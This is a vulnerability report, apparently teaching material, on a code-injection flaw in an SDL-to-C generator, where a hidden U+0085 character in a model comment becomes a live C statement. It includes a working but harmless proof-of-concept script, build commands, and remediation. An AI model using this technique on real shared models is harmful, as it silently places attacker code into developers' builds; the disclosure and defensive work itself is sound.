# Comment Injection via Unicode Line Separators in a Code Generator

| Field | Details |
|---|---|
| **Report ID** | RPT-SRC-023 |
| **Category** | Source Code Review |
| **Severity** | High |
| **CVSS v3.1** | 8.6 (`CVSS:3.1/AV:L/AC:L/PR:N/UI:R/S:C/C:H/I:H/A:H`) |
| **CWE** | CWE-94: Improper Control of Generation of Code ('Code Injection') |
| **OWASP** | Not applicable. |
| **Affected Component** | Comment-emission and re-indentation routines in the C code generator of an SDL modeling toolchain |
| **Status** | Reported |

---

## 1. Executive Summary

A modeling tool that translates SDL models into C source code inserts model comments into the generated C file as `//` line comments. The routine that adds the comment prefix only recognises the ordinary newline character, while a later re-indentation pass splits on a wider set of Unicode line separators. By placing an invisible Unicode separator inside an ordinary comment, a model author can make the second pass emit arbitrary text as a bare C statement. When a developer compiles the generated code — the normal build step — the injected statement is compiled into their program with the developer's privileges.

## 2. Vulnerability Description

The generator has two separate stages that disagree about what a line break is.

1. **Comment prefixing.** The comment-tracing routine takes the comment text and prefixes each line with `//`. It derives "lines" by splitting the string on `\n` only, then joins the pieces with the prefix.
2. **Re-indentation.** A later routine re-indents the whole generated chunk using Python's `str.splitlines()`, which treats `\r`, `\x0b` (VT), `\x0c` (FF), `\x85` (NEL), U+2028 and U+2029 as line boundaries in addition to `\n`.

The SDL lexer preserves a U+0085 NEXT LINE character inside a string literal, and the parser stores it verbatim in the comment node's payload. Because stage 1 does not see a `\n`, the whole payload — including the embedded NEL and everything after it — is treated as a single line and receives exactly one `//` prefix. Stage 2 then splits on the NEL and emits the trailing fragment as its own line, with no prefix. Anything in that fragment is ordinary C source.

The injected text can end with `//` so that the trailing source-position annotation the generator appends to each comment line is itself commented out, leaving a syntactically valid statement.

## 3. Affected Component

- Application / module: the C code generator (comment tracing and re-indentation routines) of an SDL-to-C toolchain
- Endpoint or file: `codegen.py` — comment prefixing, re-indentation, and model-comment emission paths
- Version: `Not disclosed`

## 4. Root Cause Analysis

The two line-splitting strategies are inconsistent, and only one of them is aware of the full set of Unicode separators.

```python
# Stage 1: only '\n' is treated as a line boundary
def prefix_comment_lines(self, context, comment_lines, comment_input):
    result = ""
    for line in comment_input.split("\n"):
        result += self.indent + "// " + line + "\n"
    return result

# Stage 2: str.splitlines() also splits on \r, \x0b, \x0c, \x85, U+2028, U+2029
def reindent_c_code(self, chunk, level):
    out = []
    for line in chunk.splitlines():
        out.append(self.indent * level + line)
    return "\n".join(out)
```

Risky line by line:

- `comment_input.split("\n")` — a NEL (U+0085) inside the comment payload is not a boundary here, so the tail of the comment, including the injected statement, stays attached to the prefixed line.
- `"// " + line` — only one comment marker is produced for the entire multi-separator payload.
- `chunk.splitlines()` — this pass *does* treat NEL (and CR, VT, FF, U+2028, U+2029) as a boundary, so it re-emits the tail on its own line with no `//`.
- The generated source-position suffix (for example `(line,column)`) is not itself escaped, which is why the payload ends with `//` to consume it.

Confirmed scope: the comment-tracing → re-indentation chain was verified. Two other comment emitters in the same file use the identical `\n`-only pattern; they were not independently re-verified and should be treated as likely affected, not proven.

## 5. Prerequisites and Attack Scenario

- The victim builds an untrusted SDL model with the affected generator; no account on the victim's machine is needed by the attacker.
- The attacker can modify the model text, including inserting a raw U+0085 byte inside an existing comment.
- The victim performs the normal workflow: generate C, then compile (and optionally run) the generated program.

Attack narrative: a model is shared as a normal source artifact — for example in a code review, a bug report, a training repository, or a generated project bundle. The comment looks unremarkable in any editor because NEL renders as nothing. The generator reports success with no warnings, the compiler emits at most an unused-variable warning, and the injected statement ends up in the object file that is linked into the victim's build.

## 6. Steps to Reproduce

1. Start an isolated, network-disabled container from the prebuilt image that pins the generator, the ASN.1 support-code generator and the C compiler. Confirm the generator version prints the expected pinned release.
2. Copy a genuine sample model and its ASN.1 data-view file from the toolchain's test suite into a fresh working directory.
3. Locate an existing two-line comment in the model and confirm it spans two physical lines.
4. **Attacker step.** In a copy of the model, replace the newline inside that comment with a raw U+0085 character followed by a C declaration and a trailing `//`. Verify with `repr()` that `\x85` is present in the file.
5. **Victim step.** Run the generator in C-output mode on the modified model. It reports zero warnings and zero errors and writes the generated `.c`, `.h` and datamodel files.
6. Inspect the generated C around the injected marker: the injected statement appears on its own line and does **not** begin with `//`, while the surrounding comment lines do.
7. Generate the ASN.1 support sources, then compile the generated C to an object file with the system C compiler; the compiler emits only an "unused variable" warning and exits successfully.
8. Run `nm` on the object file and confirm the injected symbol is present.
9. **Control.** Repeat steps 2–8 with a plain `\r` instead of U+0085: the prefixing routine's carriage-return handling keeps the payload commented, so no symbol appears. This isolates the Unicode separator as the bypass.

## 7. Proof of Concept

Attacker step (operates on a local copy of a sample model):

```python
p = 'model.pr'
s = open(p, encoding='utf-8').read()
old = "comment 'first line of the note,\nsecond line of the note';"
assert old in s, "target comment not found - wrong model?"
payload = ("comment 'first line of the note,"
           + "\u0085"
           + "static int poc_marker = 1; //';")
open('model_nel.pr', 'w', encoding='utf-8', newline='').write(
    s.replace(old, payload, 1))
```

Confirming the invisible byte:

```python
s = open('model_nel.pr', encoding='utf-8').read()
i = s.find('poc_marker')
print(repr(s[i-55:i+45]))
# ... 'first line of the note,\x85static int poc_marker = 1; //';\n ...
```

Victim step:

```sh
GEN=...          # pinned generator CLI
$GEN --toC model_nel.pr
# [INFO] Parsing complete. Summary, found 0 warnings and 0 errors
# [INFO] Generating C code
```

The generated C contains the injected statement as a live line:

```c
   // COMMENT first line of the note,
   static int poc_marker = 1; // (line,column)
   printf("Hello I'm good");
```

Compiling and inspecting the object:

```sh
ASN1GEN=...      # pinned ASN.1 support-code generator
$ASN1GEN -c dataview-uniq.asn model_datamodel.asn
cc -Wall -c model.c -o model.o      # exits 0 with an unused-variable warning
nm model.o | grep poc_marker
# 0000000000000104 d poc_marker.0
```

## 8. Evidence

| ID | What was done | What was observed |
|---|---|---|
| E-01 | Ran the generator on the unmodified sample model | Generated C produced with zero warnings and zero errors |
| E-02 | Replaced the newline inside an existing comment with U+0085 plus a C declaration | `repr()` of the crafted model showed `\x85` embedded in the comment string |
| E-03 | Ran the generator on the crafted model | Zero warnings and zero errors; generated C written to disk |
| E-04 | Inspected the generated C around the marker | Injected statement appeared as a bare line without a `//` prefix; neighbouring comment lines retained the prefix |
| E-05 | Compiled the generated C to an object file | Compiler exited successfully, reporting only an unused-variable warning |
| E-06 | Listed the object-file symbols | The injected symbol was present in the compiled object |
| E-07 | Repeated the run with a plain carriage return | Payload stayed commented and no symbol appeared, confirming the separator-specific bypass |

## 9. Impact

- **Confidentiality:** High — injected C can read and transmit any data the building user can access.
- **Integrity:** High — arbitrary statements are compiled into the produced binary and run with the developer's privileges.
- **Availability:** High — injected statements can terminate or disrupt the built program.
- **Business impact:** A model file is normally treated as trusted source input. A single shared model can silently place attacker code into a build artifact, including CI-produced release binaries, without any warning in the generator or compiler output.

## 10. Severity Justification

- `AV:L` — the malicious model must be supplied to a local build; there is no remote, network-facing surface.
- `AC:L` — the payload is a valid SDL string; no special build conditions are needed.
- `PR:N` — no privileges are required to author or supply a model.
- `UI:R` — the victim must open and build the model.
- `S:C` — the injected code executes in a generated binary, a component distinct from the vulnerable generator.
- `C:H/I:H/A:H` — arbitrary C is compiled and runs with the victim's privileges; the compiled symbol was confirmed with `nm`.

## 11. Remediation

1. Route every comment emitter through a single helper that prefixes lines using the same separator set that the re-indentation pass uses, or normalise all Unicode line separators before interpolation.
2. Reject or escape unexpected separators in the re-indentation routine so a line can never be emitted without the expected prefix.
3. Add regression tests covering U+0085, CR, VT, FF, U+2028 and U+2029 inside model comments.

```diff
- for line in comment_input.split("\n"):
-     result += self.indent + "// " + line + "\n"
+ for line in comment_lines(comment_input):      # splits on the full Unicode set
+     result += self.indent + "// " + escape_line_breaks(line) + "\n"

- for line in chunk.splitlines():
-     out.append(self.indent * level + line)
+ for line in chunk.split("\n"):                 # only newlines introduced above
+     out.append(self.indent * level + line)
```

## 12. Key Takeaways for Learners

- Two passes that disagree about "what is a line" are a reliable source of injection bugs; compare every splitter and joiner in the data path, not just the obvious sink.
- Invisible characters (NEL, U+2028, U+2029, VT, FF) survive most editors and diff views, so test payloads must be verified at byte level with `repr()` or a hex dump.
- A code generator is an attack surface in its own right: "the tool produced the code" does not make the output trustworthy.
- Compilation warnings are not a security control; an unused-variable warning accompanied by exit code 0 is a successful attack.
- Negative controls (the carriage-return variant that stayed commented) turn a plausible claim into a demonstrated, well-scoped finding.

## 13. Timeline

| Phase | When |
|---|---|
| Discovered | Day 0 |
| Reported | `Not provided in the original report.` |
| Fixed | `Not provided in the original report.` |

## 14. References

- CWE-94: Improper Control of Generation of Code ('Code Injection') — https://cwe.mitre.org/data/definitions/94.html
- CWE-74: Improper Neutralization of Special Elements in Output Used by a Downstream Component — https://cwe.mitre.org/data/definitions/74.html
- OWASP: Code Injection — https://owasp.org/www-community/attacks/Code_Injection
- Unicode Standard, character U+0085 NEXT LINE (NEL)
